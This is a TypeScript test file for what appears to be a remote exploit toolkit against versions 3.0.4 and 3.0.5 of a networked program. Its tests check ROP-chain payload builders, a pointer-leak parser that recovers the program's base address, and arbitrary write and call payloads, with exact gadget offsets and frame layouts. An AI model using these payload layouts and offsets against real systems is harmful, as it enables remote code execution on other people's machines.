import * as assert from "node:assert/strict";
import { test } from "node:test";
import { protoHeader, type WValues } from "../../../src/core/wire.ts";
import {
  buildV304CreationPacket,
  buildV304EchoPacket,
  buildV304Type3Packet
} from "../../../src/versions/v304/packets.ts";
import {
  buildV304B1Packet,
  buildV304B1Payload,
  buildV304B1SurvivableCallPayload,
  buildV304B1SurvivableWritePayload
} from "../../../src/versions/v304/rop.ts";
import {
  buildV305CreationPacket,
  buildV305EchoPacket,
  buildV305Type3Packet,
  parseV305EchoReplyPlaintext
} from "../../../src/versions/v305/packets.ts";
import {
  buildV305B1Packet,
  buildV305B1Payload,
  buildV305B1SurvivableCallPayload,
  buildV305B1SurvivableWritePayload,
  maxTextLengthV305B1
} from "../../../src/versions/v305/rop.ts";
import { V305_CHAIN, V305_PROFILE } from "../../../src/versions/v305/profile.ts";

const MAIN_BASE = 0x8504000n;
const W: WValues = { w20: 0xc0a8016c0000c000n, w28: 0x18083206, w2c: 0x016cc000 };

test("v3.0.5 wire builders are byte-identical to v3.0.4 for all stages", () => {
  assert.deepEqual(buildV305Type3Packet("192.168.1.108", 0xc000), buildV304Type3Packet("192.168.1.108", 0xc000));
  assert.deepEqual(buildV305CreationPacket(W.w20, 3), buildV304CreationPacket(W.w20, 3));
  assert.deepEqual(buildV305EchoPacket(W.w20), buildV304EchoPacket(W.w20));

  const v304Payload = buildV304B1Payload("Hello World!", MAIN_BASE);
  const v305Payload = buildV305B1Payload("Hello World!", MAIN_BASE);
  assert.equal(v305Payload.innerLen, 0x478);
  assert.equal(v305Payload.bodyLen, 0x490);
  assert.equal(v305Payload.rawLen, 0x4cc);
  assert.equal(v305Payload.storeCount, 6);
  assert.equal(v305Payload.maxStores, 13);
  assert.equal(v305Payload.innerLen, v304Payload.innerLen);
  assert.equal(v305Payload.rawLen, v304Payload.rawLen);
  // The B-1 packet wrapper is identical for the same inner payload.
  assert.deepEqual(buildV305B1Packet(v305Payload.payload), buildV304B1Packet(v305Payload.payload));
  assert.equal(buildV305B1Packet(v305Payload.payload).length, 0x4cc);
});

test("v3.0.5 and v3.0.4 B-1 payloads are byte-identical (unified SDK-gadget chain)", () => {
  const v304 = buildV304B1Payload("Hello World!", MAIN_BASE);
  const v305 = buildV305B1Payload("Hello World!", MAIN_BASE);
  assert.deepEqual(v305.payload, v304.payload);
  assert.equal(v305.innerLen, 0x478);
  assert.equal(v305.bodyLen, 0x490);
  assert.equal(v305.rawLen, 0x4cc);
  assert.equal(v305.storeCount, 6);
  assert.equal(v305.maxStores, 13);
  assert.equal(v305.innerLen, v304.innerLen);
  assert.equal(v305.rawLen, v304.rawLen);
  assert.equal(v305.call3Gadget, MAIN_BASE + 0x1de3068n);
  assert.equal(v305.park, MAIN_BASE + 0x1a6c794n);
  // The B-1 packet wrapper is identical for the same inner payload.
  assert.deepEqual(buildV305B1Packet(v305.payload), buildV304B1Packet(v305.payload));
  assert.equal(buildV305B1Packet(v305.payload).length, 0x4cc);

  // Unified layout: post-last-store frame at 0x408, final SDK-call frame Q=0x428.
  assert.equal(v305.payload.readBigUInt64LE(0x338), MAIN_BASE + 0x1b63770n);
  assert.equal(v305.payload.readBigUInt64LE(0x348), 0x102n);
  assert.equal(v305.payload.readBigUInt64LE(0x350), MAIN_BASE + 0x129b000n);
  assert.equal(v305.payload.readBigUInt64LE(0x360), MAIN_BASE + 0x73c40n);
  assert.equal(v305.payload.readBigUInt64LE(0x368), 0x552d6e6500000001n);
  assert.equal(v305.payload.readBigUInt64LE(0x408), MAIN_BASE + 0x1b63770n);
  assert.equal(v305.payload.readBigUInt64LE(0x410), MAIN_BASE + 0x129b000n);
  assert.equal(v305.payload.readBigUInt64LE(0x418), 0n);
  assert.equal(v305.payload.readBigUInt64LE(0x420), MAIN_BASE + 0x1de3068n);
  assert.equal(v305.payload.readBigUInt64LE(0x428 + 0x10), 0n);
  assert.equal(v305.payload.readBigUInt64LE(0x428 + 0x18), MAIN_BASE + 0x1a6c794n);
  assert.equal(v305.payload.readBigUInt64LE(0x470), 0n);
});

test("v3.0.5 echo reply parser uses V305 profile and validates low12", () => {
  const body = Buffer.alloc(0x11);
  body[0] = 2;
  body[1] = 1;
  body[2] = 8;
  body[3] = 0;
  body[4] = 0;
  body.writeBigUInt64BE(0x000000000060757dn, 5);
  body.writeUInt32BE(0x09000000, 0x0d);
  const message = Buffer.concat([protoHeader(body.length, 0x1400, { flags: 0x01 }), body]);
  const leak = parseV305EchoReplyPlaintext(message, V305_PROFILE);
  assert.deepEqual(leak, { vptr: 0x097d7560n, mainBase: 0x08504000n });

  const bad = Buffer.from(message);
  bad[0x18] = 3;
  assert.equal(parseV305EchoReplyPlaintext(bad, V305_PROFILE), null);

  // v3.0.4 and v3.0.5 share the same StationAddress vptr offset/low12.
  assert.equal(V305_PROFILE.offsets.stationAddressVptr, 0x12d3560);
  assert.equal(V305_PROFILE.leak.vptrLow12, 0x560);
});

test("v3.0.5 text/store bounds and profile default match v3.0.4", () => {
  assert.equal(maxTextLengthV305B1(), 36);
  assert.equal(V305_CHAIN.b1MaxTextBytesForBothFields, 36);
  assert.doesNotThrow(() => buildV305B1Payload("A".repeat(36), MAIN_BASE));
  assert.throws(() => buildV305B1Payload("A".repeat(37), MAIN_BASE), /fits at most|Maximum ASCII/);
  assert.throws(() => buildV305B1Payload("caf\u00e9", MAIN_BASE), /ASCII/);
  assert.equal(buildV305B1Payload("", MAIN_BASE, { profile: V305_PROFILE }).storeCount, 3);
});

test("v3.0.5 V3-A/V3-B survivable payloads are byte-identical to v3.0.4", () => {
  const value = 0x1122334455667788n;
  const S = MAIN_BASE + 0x129b000n;
  const w304 = buildV304B1SurvivableWritePayload(MAIN_BASE, value);
  const w305 = buildV305B1SurvivableWritePayload(MAIN_BASE, value);
  assert.deepEqual(w305.payload, w304.payload);
  assert.equal(w305.innerLen, 0x390);
  assert.equal(w305.bodyLen, 0x3a8);
  assert.equal(w305.rawLen, 0x3e4);
  assert.equal(w305.call3Gadget, MAIN_BASE + 0x1de3068n);
  assert.equal(w305.park, MAIN_BASE + 0x1a6c794n);
  assert.equal(w305.payload.readBigUInt64LE(0x360), MAIN_BASE + 0x73c40n);
  assert.equal(w305.payload.readBigUInt64LE(0x380), MAIN_BASE + 0x10ccn);

  const c304 = buildV304B1SurvivableCallPayload(MAIN_BASE, 0x1b63770, S);
  const c305 = buildV305B1SurvivableCallPayload(MAIN_BASE, 0x1b63770, S);
  assert.deepEqual(c305.payload, c304.payload);
  assert.equal(c305.payload.readBigUInt64LE(0x348), MAIN_BASE + 0x1b63770n);
  assert.equal(c305.payload.readBigUInt64LE(0x350), S);
  assert.equal(c305.payload.readBigUInt64LE(0x360), MAIN_BASE + 0x1de3068n);
  assert.equal(c305.payload.readBigUInt64LE(0x380), MAIN_BASE + 0x10ccn);
});
